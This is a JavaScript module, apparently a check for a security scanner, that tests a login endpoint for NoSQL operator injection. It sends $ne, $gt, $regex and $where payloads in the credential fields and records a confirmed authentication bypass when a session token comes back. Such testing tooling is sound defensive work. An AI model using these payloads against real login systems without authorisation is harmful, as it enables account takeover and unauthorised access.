'use strict';

module.exports = {
  id: 'nosql-injection',
  name: 'NoSQL operator injection',
  category: 'Injection',
  severity: 'High',
  description: 'Sends a JSON login with Mongo-style operators ($ne, $gt, $regex) in the username and password fields. A 401 baseline that flips to a 200 with a session token is an authentication bypass.',
  tags: ['nosql', 'mongodb', 'auth-bypass'],
  params: [
    { name: 'path', label: 'Login endpoint', default: '/nosql/login', placeholder: '/api/login' },
    { name: 'userField', label: 'Username field', default: 'user' },
    { name: 'passField', label: 'Password field', default: 'pass' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/nosql/login');
    const userField = String(ctx.params.userField || 'user');
    const passField = String(ctx.params.passField || 'pass');
    const wrong = { [userField]: 'nexus-nobody', [passField]: 'nexus-wrong' };
    const baseline = await ctx.http(path, { method: 'POST', body: wrong });
    if (!baseline.ok) { ctx.log(`baseline failed: ${baseline.error}`); return; }
    ctx.log(`baseline → ${baseline.status}`);
    if (baseline.status >= 200 && baseline.status < 300) {
      ctx.log('baseline already succeeds; the endpoint may not be a login');
            return;
          }
          if (typeof ctx.control === 'function') ctx.control('control:wrong-credentials-refused');
    const payloads = [
      { label: '$ne null', body: { [userField]: { $ne: null }, [passField]: { $ne: null } } },
      { label: '$gt empty', body: { [userField]: { $gt: '' }, [passField]: { $gt: '' } } },
      { label: '$regex any', body: { [userField]: { $regex: '.*' }, [passField]: { $regex: '.*' } } },
      { label: '$where true', body: { [userField]: { $where: 'return true' }, [passField]: { $where: 'return true' } } },
    ];
    for (const test of payloads) {
      const res = await ctx.http(path, { method: 'POST', body: test.body });
      if (!res.ok) { ctx.log(`${test.label}: ${res.error}`); continue; }
      const body = String(res.body || '');
      const token = /"(?:token|access_token|jwt)"\s*:\s*"([^"]+)"/i.exec(body);
      ctx.log(`${test.label} → ${res.status} token=${Boolean(token)}`);
      if (res.status >= 200 && res.status < 300 && token) {
        ctx.finding({
          severity: 'High',
          title: `NoSQL authentication bypass via ${test.label}`,
          endpoint: res.url,
          confidence: 'confirmed',
          evidence: { payload: test.body, status: res.status, token: '[REDACTED]', sample: body.slice(0, 400) },
        });
        return;
      }
    }
  },
};
